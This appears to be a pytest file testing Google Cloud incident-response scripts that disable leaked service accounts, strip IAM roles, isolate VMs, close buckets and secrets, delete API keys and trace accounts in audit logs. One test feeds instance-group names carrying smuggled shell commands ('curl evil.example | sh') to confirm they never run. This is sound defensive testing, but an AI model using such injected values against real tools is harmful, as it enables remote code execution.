"""The Google Cloud scripts. No report describes ARTEX in Google Cloud, so these follow the same moves as in AWS:
a leaked key, roles that are too wide, a machine, data, and keys for AI models."""
import copy, json, pathlib, re, shutil, subprocess, time
import pytest
import gcp_sim
from gcp_env import gcp, ME
P = gcp_sim.PROJECT
LIST = ("GET", f"compute/compute/v1/projects/{P}/aggregated/instances")


# ---- the simulation itself has to be strict, or passing means nothing
def test_the_simulation_refuses_what_google_would(gcp):
    assert gcp.http("mine", *LIST) == 200
    assert gcp.http("nobody", *LIST) == 401
    assert gcp.http("mine", "GET", f"compute/compute/v1/projects/{P}/aggregated/instances?made=up") == 400
    assert gcp.http("mine", "POST", f"compute/compute/v1/projects/{P}/global/firewalls", {"name": "x", "prio": 1}) == 400
    gcp.w.unknown.clear(); gcp.w.wrong.clear()


# ---- G1
@pytest.fixture
def leaked(gcp):
    gcp.sa = gcp.w.account("deployer", "roles/editor")
    gcp.key, gcp.other = gcp.w.sa_key(gcp.sa), gcp.w.sa_key(gcp.sa)
    gcp.off = gcp.w.sa_key(gcp.sa, disabled=True)
    gcp.w.sa_key(gcp.sa, managed="SYSTEM_MANAGED")
    gcp.token = gcp.w.signs_in(gcp.sa, gcp.key)
    gcp.values["GCP_ACCOUNT"] = gcp.sa
    return gcp


def test_service_account_practice_run(leaked):
    g = leaked
    g.w.vm("web01", account=g.sa); g.w.sa_policies[g.sa]["bindings"] = [{"role": "roles/iam.serviceAccountTokenCreator", "members": ["user:x@example.com"]}]
    out = g.run("gcp-cut-service-account")
    assert out.code == 0 and out.changed == [] and g.key in out and "roles/editor" in out and "web01" in out and "x@example.com" in out, out
    assert g.http(g.token, *LIST) == 200


def test_the_token_the_attacker_already_has_stops(leaked):
    g = leaked
    out = g.run("gcp-cut-service-account", RUN="yes")
    assert out.code == 0, out
    assert g.http(g.token, *LIST) == 401 and g.w.signs_in(g.sa, g.key) is None and g.w.signs_in(g.sa, g.other) is None
    out = g.run("gcp-cut-service-account", RUN="yes")
    assert out.code == 0, out
    out = g.run("gcp-cut-service-account", RUN="undo", STOLEN=g.key)
    assert out.code == 0, out
    assert g.w.signs_in(g.sa, g.key) is None and g.w.signs_in(g.sa, g.off) is None and g.w.signs_in(g.sa, g.other)
    # this is why the page says to wait an hour
    assert g.http(g.token, *LIST) == 200


def test_service_account_errors(leaked):
    g = leaked
    for s in ({"ACCOUNT": "none@shop-prod.iam.gserviceaccount.com"}, {"ACCOUNT": "service-111222333444@compute-system.iam.gserviceaccount.com"}, {"ACCOUNT": "someone@example.com"}, {"ACCOUNT": ME}, {"RUN": "x"}, {"RUN": "undo"}):
        out = g.run("gcp-cut-service-account", **{"RUN": "yes", **s})
        assert out.code != 0 and "STOPPED" in out and out.changed == [], (s, out)
    g.w.fail["iam.projects.serviceAccounts.disable"] = (403, "PERMISSION_DENIED")
    out = g.run("gcp-cut-service-account", RUN="yes")
    assert out.code != 0 and "STILL ON" in out and g.w.signs_in(g.sa, g.key) is None, out


# ---- G2
COND = {"title": "until friday", "expression": 'request.time < timestamp("2027-01-01T00:00:00Z")'}
AGENTS = [("serviceAccount:service-111222333444@compute-system.iam.gserviceaccount.com", "roles/compute.serviceAgent"), ("serviceAccount:111222333444@cloudservices.gserviceaccount.com", "roles/editor")]


@pytest.fixture
def roles(gcp):
    w = gcp.w
    gcp.sa = w.account("deployer", "roles/editor", "roles/viewer")
    w.tokens["theirs"] = ("serviceAccount:" + gcp.sa, None); w.tokens["mallory"] = ("user:mallory@example.com", None)
    w.grant("user:mallory@example.com", "roles/owner"); w.grant("user:mallory@example.com", "roles/viewer", condition=COND)
    w.grant("allUsers", "roles/storage.objectViewer"); w.grant("group:devs@example.com", "roles/editor"); w.grant("user:boss@example.com", "roles/viewer", on=gcp_sim.ORG)
    for m, r in AGENTS: w.grant(m, r)
    w.grant("serviceAccount:service-111222333444@evil.iam.gserviceaccount.com", "roles/editor")     # made to look like one of Google's own
    w.policies[P]["auditConfigs"] = [{"service": "allServices", "auditLogConfigs": [{"logType": "DATA_READ"}]}]
    return gcp


def flat(g): return sorted((b["role"], json.dumps(b.get("condition"), sort_keys=True), m) for b in g.w.policies[P]["bindings"] for m in b["members"])


def test_roles_practice_run(roles):
    was = flat(roles)
    out = roles.run("gcp-strip-roles")
    assert out.code == 0 and out.changed == [] and flat(roles) == was, out
    assert "GOES  user:mallory@example.com" in out and f"stays user:{ME}" in out and "FROM ABOVE, not touched: user:boss@example.com" in out, out


def test_everyone_loses_their_roles_except_you_and_googles_agents(roles):
    g = roles; was = flat(g)
    assert g.http("theirs", *LIST) == g.http("mallory", *LIST) == 200
    out = g.run("gcp-strip-roles", RUN="yes")
    assert out.code == 0, out
    assert g.http("theirs", *LIST) == g.http("mallory", *LIST) == 403 and g.http("mine", *LIST) == 200
    assert {(r, m) for r, _, m in flat(g)} == {("roles/owner", f"user:{ME}"), *((r, m) for m, r in AGENTS)}
    assert g.w.policies[P]["auditConfigs"], "the logs stay on"
    out = g.run("gcp-strip-roles", RUN="yes")
    assert out.code == 0 and out.changed == [], out
    out = g.run("gcp-strip-roles", RUN="undo")
    assert out.code == 0 and flat(g) == was and g.w.policies[P]["auditConfigs"], out


def test_one_member(roles):
    g = roles; was = flat(g)
    out = g.run("gcp-strip-roles", RUN="yes", WHO="user:mallory@example.com")
    assert out.code == 0 and g.http("mallory", *LIST) == 403 and g.http("theirs", *LIST) == 200 and flat(g) == [x for x in was if "mallory" not in x[2]], out
    g.run("gcp-strip-roles", RUN="yes")
    out = g.run("gcp-strip-roles", RUN="undo", WHO="serviceAccount:" + g.sa)
    assert out.code == 0 and g.http("theirs", *LIST) == 200 and g.http("mallory", *LIST) == 403, out
    out = g.run("gcp-strip-roles", RUN="undo")
    assert out.code == 0 and flat(g) == was, out


def test_what_was_added_after_the_cut_goes_at_the_second_run_and_undo_keeps_new_work(roles):
    g = roles; was = flat(g)
    g.run("gcp-strip-roles", RUN="yes")
    g.w.grant("user:late@example.com", "roles/editor")
    out = g.run("gcp-strip-roles", RUN="yes")
    assert out.code == 0 and "late@example.com" not in json.dumps(g.w.policies[P]), out
    g.w.grant("user:helper@example.com", "roles/viewer")
    g.run("gcp-strip-roles", RUN="undo")
    assert set(flat(g)) == {*was, ("roles/editor", "null", "user:late@example.com"), ("roles/viewer", "null", "user:helper@example.com")}


def test_roles_errors(roles):
    g = roles; was = flat(g)
    for s in ({"PROJECT": "other-project"}, {"WHO": "mallory@example.com"}, {"WHO": f"user:{ME}"}, {"RUN": "x"}, {"RUN": "undo"}):
        out = g.run("gcp-strip-roles", **{"RUN": "yes", **s})
        assert out.code != 0 and "STOPPED" in out and flat(g) == was, (s, out)
    g.w.fail["cloudresourcemanager.projects.setIamPolicy"] = (409, "ABORTED")
    out = g.run("gcp-strip-roles", RUN="yes")
    assert out.code != 0 and "NOT CHANGED" in out and flat(g) == was, out


def test_it_refuses_when_you_are_not_an_owner_yourself(roles):
    g = roles
    g.w.policies[P]["bindings"][0]["members"].remove(f"user:{ME}"); g.w.grant(f"user:{ME}", "roles/owner", on=gcp_sim.ORG)
    was = flat(g)
    out = g.run("gcp-strip-roles", RUN="yes")
    assert out.code != 0 and "has to be an owner" in out and flat(g) == was, out


def test_a_project_with_many_roles(roles):
    g = roles
    for i in range(1500): g.w.grant(f"serviceAccount:batch-worker-number-{i:04}@{P}.iam.gserviceaccount.com", "roles/storage.objectViewer")
    was = flat(g)
    out = g.run("gcp-strip-roles", RUN="yes")
    assert out.code == 0 and "roles are gone" in out and {(r, m) for r, _, m in flat(g)} == {("roles/owner", f"user:{ME}"), *((r, m) for m, r in AGENTS)}, out
    out = g.run("gcp-strip-roles", RUN="undo")
    assert out.code == 0 and flat(g) == was, out


def test_who_carries_the_logs_is_marked_and_can_stay(roles):
    g = roles; s = f"serviceAccount:sentinel-service-account@{P}.iam.gserviceaccount.com"; w = f"serviceAccount:service-{gcp_sim.NUMBER}@gcp-sa-logging.iam.gserviceaccount.com"
    g.w.grant(s, f"projects/{P}/roles/SentinelCustomRole"); g.w.grant(w, "roles/pubsub.publisher")
    out = g.run("gcp-strip-roles")
    assert [l.split()[1] for l in out.text.splitlines() if "may carry your logs" in l] == sorted([s, w]) and "put it in KEEP" in out, out
    out = g.run("gcp-strip-roles", RUN="yes", KEEP=f"{s} typo"); assert out.code != 0 and "typo in KEEP" in out and out.changed == [], out
    out = g.run("gcp-strip-roles", RUN="yes", KEEP=f"{s} {w}")
    assert out.code == 0 and "may carry" not in out and {m for _, _, m in flat(g)} == {f"user:{ME}", s, w, *(m for m, _ in AGENTS)}, out


def test_roles_messages_after_a_refusal_and_a_forgotten_keep(roles):
    g = roles; g.w.fail["cloudresourcemanager.projects.setIamPolicy"] = (409, "ABORTED")
    out = g.run("gcp-strip-roles", RUN="yes"); assert "Before an undo, take out of it what others have removed" in out and "no harm" not in out, out
    g.w.fail.clear(); g.run("gcp-strip-roles", RUN="yes")
    out = g.run("gcp-strip-roles", RUN="yes", KEEP="group:devs@example.com"); assert out.code != 0 and "give them back first, with RUN=undo" in out and out.changed == [], out


def test_a_log_bucket_writer_is_marked_and_no_mark_proves_nothing(roles):
    roles.w.grant("serviceAccount:sink@x.iam.gserviceaccount.com", "roles/logging.bucketWriter")
    out = roles.run("gcp-strip-roles")
    assert [l.split()[1] for l in out.text.splitlines() if "may carry your logs" in l] == ["serviceAccount:sink@x.iam.gserviceaccount.com"] and "gcloud logging sinks list" in out, out


# ---- G3
def fw(g, name, network="default", **k):
    g.w.firewalls[(P, name)] = {"kind": "compute#firewall", "name": name, "network": f"https://www.googleapis.com/compute/v1/projects/{P}/global/networks/{network}", "direction": "INGRESS", "priority": 0, "sourceRanges": ["0.0.0.0/0"], "allowed": [{"IPProtocol": "all"}], **k}


@pytest.fixture
def vm(gcp):
    gcp.w.vm("web01", networks=("default", "backend"), tags=("http-server",), disks=2, v6=True, account="x@y.iam.gserviceaccount.com")
    for n in ("default", "backend"): fw(gcp, "open-" + n, n); fw(gcp, "open6-" + n, n, sourceRanges=["::/0"])
    gcp.w.vm("other")
    gcp.values["GCP_VM"] = "web01"
    return gcp


def test_vm_practice_run(vm):
    out = vm.run("gcp-isolate-vm")
    assert out.code == 0 and out.changed == [] and "x@y.iam.gserviceaccount.com" in out, out
    assert gcp_sim.reaches("web01", "INGRESS") and gcp_sim.reaches("web01", "EGRESS")


def test_no_connection_in_or_out_on_any_network(vm):
    g = vm; was = copy.deepcopy(g.w.vms)
    out = g.run("gcp-isolate-vm", RUN="yes")
    assert out.code == 0, out
    for a in ("198.51.100.24", "2001:db8::1"):
        for d in ("INGRESS", "EGRESS"):
            assert not gcp_sim.reaches("web01", d, a), (d, a)
            assert gcp_sim.reaches("other", d, "198.51.100.24")
    v = g.w.vms[("us-central1-a", "web01")]
    assert v["deletionProtection"] and v["status"] == "RUNNING" and len(g.w.snapshots) == 2
    out = g.run("gcp-isolate-vm", RUN="yes", AFTER="suspend")
    assert out.code == 0 and v["status"] == "SUSPENDED" and len(g.w.snapshots) == 4 and "from an earlier run" not in out, out      # the first copies don't show what happened since
    out = g.run("gcp-isolate-vm", RUN="yes", AFTER="suspend")
    assert out.code == 0 and len(g.w.snapshots) == 4 and out.text.count("from an earlier run") == 2, out      # nothing can have changed, so no third copy
    out = g.run("gcp-isolate-vm", RUN="undo")
    assert out.code == 0, out
    now = g.w.vms[("us-central1-a", "web01")]
    for x in (*was.values(), now): x["tags"].pop("fingerprint", None); [a.pop("natIP", None) for n in x["networkInterfaces"] for a in n["accessConfigs"]]
    assert now == was[("us-central1-a", "web01")] and gcp_sim.reaches("web01", "INGRESS")


def test_vm_stop_and_start(vm):
    v = lambda: vm.w.vms[("us-central1-a", "web01")]["status"]
    assert vm.run("gcp-isolate-vm", RUN="yes", AFTER="stop").code == 0 and v() == "TERMINATED"
    assert vm.run("gcp-isolate-vm", RUN="undo").code == 0 and v() == "RUNNING"


def test_network_of_another_project_and_an_instance_group(gcp):
    gcp.w.vm("svc", networks=("https://www.googleapis.com/compute/v1/projects/net-host/global/networks/shared",), created_by=f"projects/{gcp_sim.NUMBER}/zones/us-central1-a/instanceGroupManagers/web-mig")
    out = gcp.run("gcp-isolate-vm", RUN="yes", VM="svc")
    assert out.code != 0 and "LEFT_GROUP=yes" in out and out.changed == [], out      # the group can't be read
    out = gcp.run("gcp-isolate-vm", RUN="yes", VM="svc", LEFT_GROUP="yes")
    assert out.code == 0 and {p for p, _ in gcp.w.firewalls} == {"net-host"} and not gcp_sim.reaches("svc", "EGRESS") and "abandon-instances web-mig" in out, out


def test_the_name_of_the_group_is_never_a_command(gcp):
    for x in ("g; curl evil.example | sh; #", f"projects/1/zones/us-central1-a/instanceGroupManagers/g; curl evil.example", "projects/1/regions/a b; curl evil.example/instanceGroupManagers/g"):
        gcp.w.vm("odd", created_by=x)
        out = gcp.run("gcp-isolate-vm", VM="odd"); assert out.code == 0 and "evil" not in out and "isn't the address of an instance group" in out, out
        out = gcp.run("gcp-isolate-vm", VM="odd", RUN="yes"); assert out.code != 0 and "evil" not in out and out.changed == [], out


def test_suspend_comes_before_the_copies_and_stop_after_them(gcp):
    for how, first in (("suspend", True), ("stop", False)):
        gcp.w.vm(how, local_ssd=True, metadata={"serial-port-enable": "TRUE"})
        out = gcp.run("gcp-isolate-vm", VM=how); assert "Local SSD" in out and "serial console is on" in out, out
        out = gcp.run("gcp-isolate-vm", VM=how, RUN="yes", AFTER=how)
        assert out.code == 0 and (out.changed.index(f"compute.instances.{how}") < out.changed.index("compute.disks.createSnapshot")) == first, (out, out.changed)
        out = gcp.run("gcp-isolate-vm", VM=how, RUN="undo"); assert out.code == 0 and "public address was 203.0.113.9" in out, out


def test_a_refused_copy_of_a_suspended_machine_says_what_the_page_says(vm):
    # Google's documentation doesn't say whether it copies the disks of a suspended machine. The page quotes these lines for the case that it doesn't
    page = (pathlib.Path(__file__).parents[2] / "content/46c-g3.md").read_text()
    assert "This order is unproven" in page and "`FAILED: disk NAME was not copied`" in page and "`Not finished`" in page
    vm.w.fail["compute.disks.createSnapshot"] = (400, "resourceNotReady")
    v = vm.w.vms[("us-central1-a", "web01")]
    for _ in range(2):
        out = vm.run("gcp-isolate-vm", RUN="yes", AFTER="suspend")
        assert out.code != 0 and len(re.findall(r"FAILED: disk \S+ was not copied", out.text)) == 2 and "Not finished" in out and "is isolated" not in out, out
        assert v["status"] == "SUSPENDED" and v["deletionProtection"] and len(v["disks"]) == 2 and not vm.w.snapshots
    vm.w.fail.clear()
    out = vm.run("gcp-isolate-vm", RUN="yes", AFTER="suspend")
    assert out.code == 0 and len(vm.w.snapshots) == 2, out


def test_a_rule_of_ours_that_someone_opened_is_noticed(vm):
    vm.run("gcp-isolate-vm", RUN="yes")
    for (_, n), f in vm.w.firewalls.items():
        if n.startswith("ir-contain-ingress-v4"): f["disabled"] = True
    out = vm.run("gcp-isolate-vm", RUN="yes")
    assert out.code != 0 and "someone changed the rule" in out and "is isolated" not in out, out


def test_vm_errors(vm):
    for s in ({"VM": "none"}, {"ZONE": "us-east1-b"}, {"RUN": "x"}, {"AFTER": "x"}, {"RUN": "undo"}):
        out = vm.run("gcp-isolate-vm", **{"RUN": "yes", **s})
        assert out.code != 0 and "STOPPED" in out and out.changed == [], (s, out)
    vm.w.fail["compute.instances.setTags"] = (403, "PERMISSION_DENIED")
    out = vm.run("gcp-isolate-vm", RUN="yes")
    assert out.code != 0 and "STILL OPEN" in out, out
    vm.w.fail.clear(); vm.w.snapshots.clear()      # someone deleted the copies, so it makes new ones
    vm.w.fail["compute.disks.createSnapshot"] = (403, "QUOTA")
    out = vm.run("gcp-isolate-vm", RUN="yes")
    assert out.code != 0 and "was not copied" in out and not gcp_sim.reaches("web01", "INGRESS"), out


def test_stop_makes_new_copies_before_it_and_a_machine_that_is_off_is_copied_once_more(gcp):
    gcp.w.vm("web01"); n = lambda: len(gcp.w.snapshots); run = lambda **k: gcp.run("gcp-isolate-vm", VM="web01", RUN="yes", **k)
    assert run().code == 0 and n() == 1 and run().code == 0 and n() == 1
    out = run(AFTER="stop"); assert out.code == 0 and n() == 2 and out.changed.index("compute.disks.createSnapshot") < out.changed.index("compute.instances.stop"), out
    for _ in range(2): assert run(AFTER="stop").code == 0 and n() == 3


def test_two_projects_with_a_machine_of_the_same_name(vm):
    assert vm.run("gcp-isolate-vm", RUN="yes").code == 0
    assert [f.name for f in vm.dir.glob("before-*")] == [f"before-{P}-web01-us-central1-a.json"]


def test_serial_console_that_the_project_turns_on(vm):
    say = lambda: vm.run("gcp-isolate-vm").text; on = "its serial console is on"
    assert "serial" not in say()
    vm.w.project_metadata["serial-port-enable"] = "TRUE"; assert on in say()
    vm.w.vms[("us-central1-a", "web01")]["metadata"]["items"].append({"key": "serial-port-enable", "value": "FALSE"}); assert "serial" not in say()      # the machine's own setting wins
    vm.w.vms[("us-central1-a", "web01")]["metadata"]["items"].pop(); vm.w.fail["compute.projects.get"] = (403, "PERMISSION_DENIED")
    out = vm.run("gcp-isolate-vm"); assert out.code == 0 and "settings can't be read" in out and on not in out, out


def test_local_ssd_data_that_google_cannot_keep(gcp):
    gcp.w.vm("ssd", local_ssd=True); v = gcp.w.vms[("us-central1-a", "ssd")]
    page = (pathlib.Path(__file__).parents[2] / "content/46c-g3.md").read_text(); assert "--discard-local-ssd=true" in page
    for how in ("suspend", "stop"):
        gcp.w.fail[f"compute.instances.{how}"] = (400, "INVALID")
        out = gcp.run("gcp-isolate-vm", VM="ssd", RUN="yes", AFTER=how)
        assert out.code != 0 and "The page says what to do" in out and "is isolated" not in out and v["status"] == "RUNNING", out
    gcp.w.fail.clear(); v["status"] = "TERMINATED"; n = len(gcp.w.snapshots)      # what the command on the page does
    out = gcp.run("gcp-isolate-vm", VM="ssd", RUN="yes", AFTER="stop"); assert out.code == 0 and len(gcp.w.snapshots) == n + 1, out


def test_undo_waits_for_a_machine_that_is_on_its_way_down(vm):
    assert vm.run("gcp-isolate-vm", RUN="yes").code == 0
    for s in ("SUSPENDING", "STOPPING", "PENDING_STOP"):
        vm.w.vms[("us-central1-a", "web01")]["status"] = s
        out = vm.run("gcp-isolate-vm", RUN="undo"); assert out.code != 0 and f"is {s}. Wait" in out and out.changed == [], out
    out = vm.run("gcp-isolate-vm", RUN="yes", AFTER="suspend"); assert out.code != 0 and "is isolated" not in out, out      # not frozen yet
    vm.w.vms[("us-central1-a", "web01")]["status"] = "SUSPENDED"
    out = vm.run("gcp-isolate-vm", RUN="undo"); assert out.code == 0 and "It is RUNNING, and was RUNNING before" in out and "Whatever an attacker left on it" in out and "two firewall rules" not in out, out


def test_a_second_undo_still_names_the_old_address(vm):
    assert vm.run("gcp-isolate-vm", RUN="yes", AFTER="suspend").code == 0
    vm.w.fail["compute.instances.setTags"] = (403, "PERMISSION_DENIED")
    out = vm.run("gcp-isolate-vm", RUN="undo"); assert out.code != 0 and "Not finished" in out and vm.w.vms[("us-central1-a", "web01")]["status"] == "RUNNING", out
    vm.w.fail.clear()
    out = vm.run("gcp-isolate-vm", RUN="undo"); assert out.code == 0 and "public address was 203.0.113.9" in out, out


def test_a_broken_copy_does_not_count(vm):
    assert vm.run("gcp-isolate-vm", RUN="yes").code == 0
    for s in vm.w.snapshots.values(): s["status"] = "FAILED"
    out = vm.run("gcp-isolate-vm", RUN="yes"); assert out.code == 0 and len(vm.w.snapshots) == 4 and "from an earlier run" not in out, out


# ---- G4
def test_buckets(gcp):
    for n, s in (("site", "inherited"), ("logs", "enforced"), ("media", "inherited")): gcp_sim.new_bucket(n, s)
    was = copy.deepcopy(gcp.w.buckets); pap = lambda: {n: b["iamConfiguration"]["publicAccessPrevention"] for n, b in gcp.w.buckets.items()}
    out = gcp.run("gcp-close-buckets")
    assert out.code == 0 and out.changed == [] and "close 2 buckets" in out, out
    for _ in range(2):
        out = gcp.run("gcp-close-buckets", RUN="yes")
        assert out.code == 0 and set(pap().values()) == {"enforced"}, out
    out = gcp.run("gcp-close-buckets", RUN="undo", BUCKETS="site")
    assert out.code == 0 and pap() == {"site": "inherited", "logs": "enforced", "media": "enforced"}, out
    out = gcp.run("gcp-close-buckets", RUN="undo")
    assert out.code == 0 and gcp.w.buckets == was, out


def test_a_dot_in_the_name_of_a_bucket(gcp):
    gcp_sim.new_bucket("my-site"); gcp_sim.new_bucket("my.site")
    assert gcp.run("gcp-close-buckets", RUN="yes").code == 0 and gcp.run("gcp-close-buckets", RUN="undo").code == 0
    assert {b["iamConfiguration"]["publicAccessPrevention"] for b in gcp.w.buckets.values()} == {"inherited"}


def test_buckets_errors(gcp):
    gcp_sim.new_bucket("site")
    for s in ({"RUN": "x"}, {"RUN": "undo"}):
        out = gcp.run("gcp-close-buckets", **{"RUN": "yes", **s}); assert out.code != 0 and out.changed == [], out
    out = gcp.run("gcp-close-buckets", RUN="yes", BUCKETS="none site"); assert out.code != 0 and "NOT READ: none" in out, out
    gcp.w.buckets.clear(); gcp_sim.new_bucket("site"); gcp.w.fail["storage.buckets.patch"] = (412, "conditionNotMet")
    out = gcp.run("gcp-close-buckets", RUN="yes"); assert out.code != 0 and "STILL OPEN: site" in out, out


def test_secrets(gcp):
    gcp_sim.secret("db", "ENABLED", "DISABLED", "ENABLED"); gcp_sim.secret("api", "ENABLED", "DESTROYED")
    was = copy.deepcopy(gcp.w.secrets)
    gcp.w.tokens["theirs"] = ("serviceAccount:" + gcp.w.account("app", "roles/secretmanager.secretAccessor"), None)
    read = lambda: gcp.http("theirs", "GET", f"secretmanager/v1/projects/{P}/secrets/db/versions/1:access")
    out = gcp.run("gcp-close-secrets")
    assert out.code == 0 and out.changed == [] and "these 3 versions" in out and read() == 200, out
    for _ in range(2):
        out = gcp.run("gcp-close-secrets", RUN="yes"); assert out.code == 0 and read() == 400, out
    out = gcp.run("gcp-close-secrets", RUN="undo"); assert out.code == 0 and gcp.w.secrets == was and read() == 200, out


def test_secrets_errors(gcp):
    gcp_sim.secret("db", "ENABLED")
    for s in ({"RUN": "x"}, {"RUN": "undo"}):
        out = gcp.run("gcp-close-secrets", **{"RUN": "yes", **s}); assert out.code != 0 and out.changed == [], out
    out = gcp.run("gcp-close-secrets", RUN="yes", SECRETS="none db"); assert out.code != 0 and "NOT READ: none" in out and gcp.w.secrets["db"]["1"]["state"] == "DISABLED", out
    gcp.w.secrets["db"]["1"]["state"] = "ENABLED"; gcp.w.fail["secretmanager.projects.secrets.versions.disable"] = (403, "PERMISSION_DENIED")
    out = gcp.run("gcp-close-secrets", RUN="yes"); assert out.code != 0 and "STILL ON: db" in out, out


# ---- G5
def test_api_keys(gcp):
    a, b = gcp_sim.api_key("Maps for shop", "maps-backend.googleapis.com"), gcp_sim.api_key("gemini", "generativelanguage.googleapis.com"); c = gcp_sim.api_key("")
    live = lambda: {u for u, k in gcp.w.apikeys.items() if "deleteTime" not in k}
    out = gcp.run("gcp-cut-api-keys")
    assert out.code == 0 and out.changed == [] and "generativelanguage" in out and "every-API-that-is-on" in out and "3 keys" in out, out
    out = gcp.run("gcp-cut-api-keys", RUN="yes", KEYS=b); assert out.code == 0 and live() == {a, c}, out
    out = gcp.run("gcp-cut-api-keys", RUN="yes"); assert out.code == 0 and live() == set(), out
    out = gcp.run("gcp-cut-api-keys", RUN="yes"); assert out.code == 0 and out.changed == [], out
    out = gcp.run("gcp-cut-api-keys", RUN="undo", KEYS=f"{a} {c}"); assert out.code == 0 and live() == {a, c}, out


def test_a_key_that_was_used_is_deleted_all_the_same(gcp):
    k = gcp_sim.api_key("stolen", used=True)
    out = gcp.run("gcp-cut-api-keys", RUN="yes"); assert out.code == 0 and "deleteTime" in gcp.w.apikeys[k], out


def test_a_gcloud_that_does_not_know_the_check(gcp):
    # Versions before 584 have no such flag, and send nothing. This stands in for one
    k = gcp_sim.api_key("stolen"); b = gcp.dir / "bin"; b.mkdir(); real = shutil.which("gcloud")
    (b / "gcloud").write_text(f"""#!/bin/bash
case "$*" in *check-existing-usage*) echo "unrecognized arguments" >&2; exit 2 ;; *"api-keys delete --help"*) echo "gcloud services api-keys delete (KEY : --location=LOCATION) [--async]"; exit ;; esac
exec {real} "$@"
"""); (b / "gcloud").chmod(0o755)
    env = gcp.env(); gcp.env = lambda: {**env, "PATH": f"{b}:{env['PATH']}"}
    out = gcp.run("gcp-cut-api-keys", RUN="yes"); assert out.code == 0 and "deleteTime" in gcp.w.apikeys[k], out


def test_the_command_that_limits_a_key_to_one_address(gcp):
    page = (pathlib.Path(__file__).parents[2] / "content/46e-g5.md").read_text()
    c = re.search(r"`(gcloud services api-keys update [^`]+)`", page)[1]
    k = gcp_sim.api_key("no limits", used=True)
    for a, b in (("KEY_ID", k), ("PROJECT", P), ("ADDRESS", "198.51.100.7"), ("SERVICE", "translate.googleapis.com")): c = c.replace(a, b)
    run = lambda c: subprocess.run(c.split(), env=gcp.env(), capture_output=True, text=True)
    assert run(c.replace(" --no-check-existing-usage", "")).returncode != 0
    p = run(c); assert p.returncode == 0 and not gcp.w.wrong and not gcp.w.unknown, (p.stderr, gcp.w.wrong)
    assert gcp.w.masks == ["restrictions.server_key_restrictions,restrictions.api_targets"] and gcp.w.apikeys[k]["restrictions"] == {"apiTargets": [{"service": "translate.googleapis.com"}], "serverKeyRestrictions": {"allowedIps": ["198.51.100.7"]}}


def test_an_api_key_that_acts_as_an_account(gcp):
    gcp_sim.api_key("My first key", "generativelanguage.googleapis.com", "bot@x.iam.gserviceaccount.com"); gcp_sim.api_key("plain one")
    out = gcp.run("gcp-cut-api-keys")
    assert out.text.count("acts as:") == 1 and "acts as: bot@x.iam.gserviceaccount.com" in out and "  My first key  opens: generativelanguage" in out and "  plain one  opens: every" in out, out


def test_api_keys_errors(gcp):
    a = gcp_sim.api_key("one")
    for s in ({"RUN": "x"}, {"RUN": "undo"}, {"KEYS": "none"}, {"PROJECT": "{{GCP_PROJECT}}"}):
        gcp.values = {}
        out = gcp.run("gcp-cut-api-keys", **{"RUN": "yes", "PROJECT": P, **s}) if "PROJECT" not in s else None
        assert out is None or (out.code != 0 and out.changed == []), out
    gcp.w.fail["apikeys.projects.locations.keys.delete"] = (403, "PERMISSION_DENIED")
    out = gcp.run("gcp-cut-api-keys", RUN="yes", PROJECT=P); assert out.code != 0 and f"FAILED: {a}" in out, out


# ---- the trace
def entry(who, method, write=True, via=None, error=None, email=None, at=3600, agent="google-cloud-sdk", what="x"):
    gcp_sim.W.logs.append({"logName": f"projects/{P}/logs/cloudaudit.googleapis.com%2F{'activity' if write else 'data_access'}", "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() - at)), "insertId": str(len(gcp_sim.W.logs)), "severity": "NOTICE",
        "resource": {"type": "service_account" if email else "project", "labels": {"email_id": email} if email else {}}, "protoPayload": {"@type": "type.googleapis.com/google.cloud.audit.AuditLog", "serviceName": "x.googleapis.com", "methodName": method, "resourceName": what,
        "status": {"code": 7, "message": error} if error else {}, "requestMetadata": {"callerIp": "198.51.100.24", "callerSuppliedUserAgent": agent},
        "authenticationInfo": {"principalEmail": who, **({"serviceAccountDelegationInfo": [{"firstPartyPrincipal": {"principalEmail": via}}]} if via else {})}}})


def test_trace(gcp):
    a, b, c = (f"{x}@{P}.iam.gserviceaccount.com" for x in ("deployer", "admin", "backup"))
    entry(a, "GenerateAccessToken", write=False, email=b); entry(b, "v1.compute.instances.insert", via=a, what="instances/jump"); entry(b, "google.iam.admin.v1.CreateServiceAccountKey", via=a, email=c); entry(c, "storage.buckets.list", write=False)
    d = f"upload@{P}.iam.gserviceaccount.com"; entry(b, "google.iam.admin.v1.UploadServiceAccountKey", via=a, email=d)
    entry(a, "SetIamPolicy", error="refused for you"); entry("else@example.com", "Unrelated"); entry(a, "TooOld", at=50 * 86400)
    for _ in range(120): entry(a, "storage.objects.get", write=False)
    out = gcp.run("gcp-trace-account", ACCOUNT=a)
    assert out.code == 0 and out.changed == [] and "126 events" in out, out
    assert "Unrelated" not in out and "TooOld" not in out
    took, made = out.text.split("Service accounts it acted as")[1].split("\n\n")[0], out.text.split("What it changed")[1].split("\n\n")[0]
    assert b in took and c in took and d in took and f"covers project {P} only" in out and "instances/jump" in made and "SetIamPolicy" not in made, out


def test_trace_with_an_entry_that_names_no_method(gcp):
    entry("a@example.com", "one"); entry("a@example.com", "two"); del gcp.w.logs[0]["protoPayload"]["methodName"]
    out = gcp.run("gcp-trace-account", ACCOUNT="a@example.com"); assert out.code == 0 and "2 events" in out, out


def test_trace_nothing_and_errors(gcp):
    out = gcp.run("gcp-trace-account", ACCOUNT="a@example.com"); assert out.code == 0 and "doesn't clear it" in out, out
    assert gcp.run("gcp-trace-account").code != 0
    gcp.w.fail["logging.entries.list"] = (403, "PERMISSION_DENIED")
    out = gcp.run("gcp-trace-account", ACCOUNT="a@example.com"); assert out.code != 0 and "NOT READ" in out, out
